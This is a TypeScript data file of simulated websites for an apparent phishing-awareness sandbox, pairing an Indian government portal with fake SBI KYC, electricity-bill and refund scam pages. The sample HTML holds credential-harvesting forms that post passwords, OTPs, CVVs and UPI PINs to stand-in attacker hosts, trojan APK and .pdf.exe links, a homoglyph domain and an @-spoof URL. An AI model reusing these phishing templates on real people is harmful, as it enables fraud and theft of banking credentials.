import type { CookieEntry } from './../engine/types';

export interface SandboxLinkItem {
  label: string;
  url: string;
  hint: string;
}

export interface SandboxDownloadItem {
  label: string;
  filename: string;
  sourceUrl: string;
  mimeType: string;
  sizeLabel: string;
}

export interface SandboxSite {
  id: string;
  url: string;
  title: string;
  badgeLabel: string;
  summary: string;
  redirectHops: string[];
  headers: Record<string, string>;
  rawHtml: string;
  cookies: CookieEntry[];
  links: SandboxLinkItem[];
  downloads: SandboxDownloadItem[];
}

export const SANDBOX_SITES: SandboxSite[] = [
  {
    id: 'safe-sancharsaathi',
    url: 'https://sancharsaathi.gov.in/',
    title: 'Sanchar Saathi — Official Citizen Portal (Simulated Safe Control)',
    badgeLabel: 'Safe Control',
    summary:
      'Official citizen cyber-safety portal with strict essential cookies only, zero third-party ad trackers, and clean HTTPS forms.',
    redirectHops: ['200 OK https://sancharsaathi.gov.in/'],
    headers: {
      'strict-transport-security': 'max-age=31536000; includeSubDomains',
      'x-frame-options': 'SAMEORIGIN',
      'content-security-policy': "default-src 'self'",
    },
    rawHtml: `<!doctype html><html><head><title>Sanchar Saathi — DoT Citizen Portal</title></head><body>
      <header><h1>Report Suspected Fraud Communication (Chakshu)</h1></header>
      <div class="cookie-banner">We use strictly necessary session cookies only. <button>Essential Only</button></div>
      <form action="/submit-report" method="POST"><input type="text" name="mobile" /></form>
      <a href="/guides/Citizen_Cyber_Guide.pdf" download>Download Official Safety Guide (PDF)</a>
    </body></html>`,
    cookies: [
      {
        name: '__Host-session_id',
        domain: 'sancharsaathi.gov.in',
        httpOnly: true,
        secure: true,
        sameSite: 'Strict',
        category: 'essential',
      },
    ],
    links: [
      {
        label: 'Visit Official Portal Home',
        url: 'https://sancharsaathi.gov.in/',
        hint: 'Legitimate .gov.in portal',
      },
      {
        label: 'Check Suspicious Ad-Heavy Blog',
        url: 'https://daily-tech-pulse.example.com/deals',
        hint: 'Safe domain, aggressive cookies',
      },
      {
        label: 'Suspicious "SBI KYC Update" Link',
        url: 'https://ѕbi-kyc-verify.top/login',
        hint: 'Contains Cyrillic homoglyph + .top TLD',
      },
    ],
    downloads: [
      {
        label: 'Download Citizen Cyber Guide (PDF)',
        filename: 'Citizen_Cyber_Guide.pdf',
        sourceUrl: 'https://sancharsaathi.gov.in/guides/Citizen_Cyber_Guide.pdf',
        mimeType: 'application/pdf',
        sizeLabel: '420 KB',
      },
    ],
  },
  {
    id: 'dark-pattern-blog',
    url: 'https://daily-tech-pulse.example.com/deals',
    title: 'Daily Tech Pulse — Ad & Cookie Dark-Pattern Demo',
    badgeLabel: 'Privacy Trap',
    summary:
      'URL itself is not phishing, but background inspection reveals a manipulative "Accept All" banner with pre-checked marketing consent and 4 ad/analytics trackers.',
    redirectHops: ['200 OK https://daily-tech-pulse.example.com/deals'],
    headers: {
      'strict-transport-security': 'max-age=86400',
    },
    rawHtml: `<!doctype html><html><head><title>Daily Tech Pulse — Best Gadget Deals</title>
      <script src="https://www.googletagmanager.com/gtm.js?id=GTM-DEMO"></script>
      <script src="https://connect.facebook.net/en_US/fbevents.js"></script>
      <script src="https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js"></script>
    </head><body>
      <div class="consent-modal">
        <p>We & 240 partners use cookies for personalized ads.</p>
        <label><input type="checkbox" checked /> Share data with third-party advertising partners</label>
        <button>Accept All</button>
      </div>
      <a href="https://portal.example.org@evil-cdn.click/refund">Claim Instant Cashback Voucher</a>
    </body></html>`,
    cookies: [
      { name: 'session_pref', domain: 'daily-tech-pulse.example.com', httpOnly: true, secure: true, sameSite: 'Lax', category: 'essential' },
      { name: '_ga', domain: '.example.com', httpOnly: false, secure: true, sameSite: 'Lax', category: 'analytics' },
      { name: '_fbp', domain: '.example.com', httpOnly: false, secure: true, sameSite: 'None', category: 'advertising' },
      { name: 'IDE', domain: '.doubleclick.net', httpOnly: false, secure: true, sameSite: 'None', category: 'advertising' },
    ],
    links: [
      {
        label: 'Sponsored "Cashback Voucher" Link',
        url: 'https://portal.example.org@evil-cdn.click/refund',
        hint: 'Uses @ credential spoofing',
      },
      {
        label: 'Return to Official Safe Control',
        url: 'https://sancharsaathi.gov.in/',
        hint: 'Clean .gov.in portal',
      },
    ],
    downloads: [
      {
        label: 'Download Deal Checklist (TXT)',
        filename: 'Gadget_Deals_2026.txt',
        sourceUrl: 'https://daily-tech-pulse.example.com/Gadget_Deals_2026.txt',
        mimeType: 'text/plain',
        sizeLabel: '14 KB',
      },
    ],
  },
  {
    id: 'sbi-homoglyph-phish',
    url: 'https://ѕbi-kyc-verify.top/login',
    title: 'URGENT: KYC Re-Verification Required (Simulated Phish)',
    badgeLabel: 'Critical Phish',
    summary:
      'Impersonates SBI using a Cyrillic "ѕ" homoglyph and ".top" TLD, posts NetBanking/OTP credentials to a third-party collector over HTTP, and pushes a trojan APK.',
    redirectHops: [
      '302 https://bit.ly/sbi-kyc-urgent -> https://ѕbi-kyc-verify.top/login',
    ],
    headers: {
      'x-powered-by': 'unknown-proxy',
    },
    rawHtml: `<!doctype html><html><head><title>OnlineSBI — Urgent KYC Update</title>
      <meta http-equiv="refresh" content="30;url=http://198.51.100.44/collect" />
    </head><body>
      <h2>Your account will be suspended within 2 hours!</h2>
      <form action="http://198.51.100.44/steal-creds" method="POST">
        <input type="text" name="username" placeholder="NetBanking User ID" />
        <input type="password" name="password" placeholder="Password" />
        <input type="text" name="otp" placeholder="Enter 6-digit OTP" />
      </form>
      <a href="http://198.51.100.44/SBI_KYC_QuickUpdate.apk" download>Install Official KYC App (.apk)</a>
    </body></html>`,
    cookies: [
      { name: 'phish_track', domain: 'xn--bi-kyc-verify-x1a.top', httpOnly: false, secure: false, sameSite: 'None', category: 'advertising' },
    ],
    links: [
      {
        label: 'Alternative Electricity Disconnection Scam',
        url: 'http://mahavitaran-bill-update.xyz/pay',
        hint: 'Insecure HTTP + .xyz brand spoof',
      },
      {
        label: 'Go Back to Official Sanchar Saathi',
        url: 'https://sancharsaathi.gov.in/',
        hint: 'Safe portal',
      },
    ],
    downloads: [
      {
        label: 'Download "SBI_KYC_QuickUpdate.apk"',
        filename: 'SBI_KYC_QuickUpdate.apk',
        sourceUrl: 'http://198.51.100.44/SBI_KYC_QuickUpdate.apk',
        mimeType: 'application/vnd.android.package-archive',
        sizeLabel: '4.8 MB',
      },
    ],
  },
  {
    id: 'mahavitaran-apk-scam',
    url: 'http://mahavitaran-bill-update.xyz/pay',
    title: 'Electricity Disconnection Notice — Tonight 9:30 PM (Simulated Scam)',
    badgeLabel: 'Malicious APK',
    summary:
      'Classic Mumbai/Maharashtra electricity-bill scam over unencrypted HTTP pushing an Android .apk trojan disguised as a bill updater.',
    redirectHops: ['200 OK http://mahavitaran-bill-update.xyz/pay'],
    headers: {},
    rawHtml: `<!doctype html><html><head><title>Mahavitaran Quick Bill Update</title></head><body>
      <h2>Power disconnection scheduled tonight unless bill app is updated</h2>
      <form action="http://mahavitaran-bill-update.xyz/submit" method="POST">
        <input type="text" name="cardnumber" placeholder="Debit Card Number" />
        <input type="password" name="cvv" placeholder="CVV" />
      </form>
      <a href="http://mahavitaran-bill-update.xyz/Mahavitaran_Bill_Update.apk" download>Download Bill Receipt App (.apk)</a>
    </body></html>`,
    cookies: [
      { name: 'uid_session', domain: 'mahavitaran-bill-update.xyz', httpOnly: false, secure: false, sameSite: 'None', category: 'unknown' },
    ],
    links: [
      {
        label: 'Open Safe Official Portal',
        url: 'https://sancharsaathi.gov.in/',
        hint: 'Legitimate .gov.in portal',
      },
    ],
    downloads: [
      {
        label: 'Download "Electricity_Bill_Receipt.pdf.exe"',
        filename: 'Electricity_Bill_Receipt.pdf.exe',
        sourceUrl: 'http://mahavitaran-bill-update.xyz/Electricity_Bill_Receipt.pdf.exe',
        mimeType: 'application/pdf',
        sizeLabel: '1.9 MB',
      },
    ],
  },
  {
    id: 'userinfo-spoof-refund',
    url: 'https://portal.example.org@evil-cdn.click/refund',
    title: 'Tax / Cashback Refund Claim (Simulated @-Spoof)',
    badgeLabel: '@-Spoof Trap',
    summary:
      'Exploits URL userinfo syntax ("trusted.org@evil.click") to deceive users into thinking they are visiting portal.example.org while connecting to evil-cdn.click.',
    redirectHops: ['200 OK https://portal.example.org@evil-cdn.click/refund'],
    headers: {},
    rawHtml: `<!doctype html><html><head><title>Instant Refund Portal</title>
      <script src="https://criteo.com/pixel.js"></script>
    </head><body>
      <form action="https://evil-cdn.click/claim" method="POST">
        <input type="password" name="pin" placeholder="UPI PIN to Receive Refund" />
      </form>
    </body></html>`,
    cookies: [
      { name: '_fbc', domain: 'evil-cdn.click', httpOnly: false, secure: false, sameSite: 'None', category: 'advertising' },
    ],
    links: [
      {
        label: 'Return to Safety',
        url: 'https://sancharsaathi.gov.in/',
        hint: 'Official safe portal',
      },
    ],
    downloads: [
      {
        label: 'Download "Refund_Voucher.apk"',
        filename: 'Refund_Voucher.apk',
        sourceUrl: 'https://evil-cdn.click/Refund_Voucher.apk',
        mimeType: 'application/vnd.android.package-archive',
        sizeLabel: '3.2 MB',
      },
    ],
  },
];

function canonicalizeForLookup(rawUrl: string): string {
  const trimmed = rawUrl.trim().replace(/\/+$/, '');
  try {
    return new URL(trimmed).toString().toLowerCase().replace(/\/+$/, '');
  } catch {
    return trimmed.toLowerCase();
  }
}

export function findSandboxSiteByUrl(rawUrl: string): SandboxSite | undefined {
  const normalizedTarget = canonicalizeForLookup(rawUrl);
  return SANDBOX_SITES.find((site) => canonicalizeForLookup(site.url) === normalizedTarget);
}
